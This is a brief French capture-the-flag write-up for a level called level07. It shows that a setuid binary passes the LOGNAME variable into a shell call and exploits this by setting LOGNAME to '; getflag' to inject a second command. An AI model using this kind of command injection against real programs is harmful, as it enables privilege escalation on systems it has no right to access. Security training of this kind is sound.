Reflexe:
```bash
ls -la
```

--> On a un executable : **./level07** (cree par flag07)
--> Cela print "level07"

en fesant `ltrace ./level07`, on voit que cela cherche "LOGNAME" dans l'env, puis call /`bin/echo level07` (appel systeme).

--> On peut donc changer l'appel 

```bash
export LOGNAME="; getflag"
./level07
```

--> Et on a deja notre flag !